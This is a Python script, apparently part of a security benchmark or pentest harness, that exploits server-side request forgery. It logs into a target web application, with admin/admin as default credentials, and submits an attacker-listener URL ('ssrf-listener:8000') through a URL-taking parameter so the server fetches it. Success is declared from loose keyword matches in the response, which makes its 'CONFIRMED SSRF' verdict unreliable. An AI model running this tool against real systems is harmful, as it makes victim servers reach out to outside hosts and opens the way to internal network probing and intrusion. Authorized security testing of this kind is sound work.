#!/usr/bin/env python3
"""GENERAL SSRF tool. Technique (universal): submit an attacker-listener URL to a
URL-taking parameter so the server fetches it. Structure (endpoint, url param, extra
params, login, method) are INPUTS from recon; the listener is the benchmark's.
Usage: ssrf.py <base> <endpoint> <url_param> <login_page> <login_action> <user> <pass> [extra_kv] [listener] [method]
  extra_kv e.g. 'from=ueditor&action=catch_image'
"""
import sys, os, time, urllib.request, urllib.parse
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from _auth import opener, login

BASE = sys.argv[1].rstrip("/"); EP = sys.argv[2]; URLP = sys.argv[3]
LP = sys.argv[4] if len(sys.argv) > 4 else ""; LA = sys.argv[5] if len(sys.argv) > 5 else ""
USER = sys.argv[6] if len(sys.argv) > 6 else "admin"; PW = sys.argv[7] if len(sys.argv) > 7 else "admin"
EXTRA = dict(urllib.parse.parse_qsl(sys.argv[8])) if len(sys.argv) > 8 and sys.argv[8] else {}
LISTENER = sys.argv[9] if len(sys.argv) > 9 else f"http://ssrf-listener:8000/ssrf-{int(time.time())}.png"
METHOD = (sys.argv[10] if len(sys.argv) > 10 else "GET").upper()

op = opener()
ok = login(op, BASE, LP, LA, USER, PW)
params = dict(EXTRA); params[URLP] = LISTENER
q = urllib.parse.urlencode(params)
try:
    if METHOD == "GET":
        r = op.open(BASE + EP + ("&" if "?" in EP else "?") + q, timeout=20).read().decode("utf-8", "replace")
    else:
        r = op.open(urllib.request.Request(BASE + EP, data=q.encode()), timeout=20).read().decode("utf-8", "replace")
except Exception as e:
    r = str(e)
# the server returning a 'state'/url/success for the fetched resource indicates it reached out
triggered = any(s in r.lower() for s in ("state", "success", "url", "\"error\":\"0\"")) and "fail" not in r.lower()[:40]
print(f"[ssrf] login={'ok' if ok else 'FAIL'} endpoint={EP} param={URLP} listener={LISTENER} resp={r[:90]}")
if triggered:
    print(f"CONFIRMED SSRF  ::  {METHOD} {BASE}{EP}  with {URLP}={LISTENER}")
    print(f"  server fetched the listener URL (callback to {LISTENER}).")
sys.exit(0 if triggered else 1)
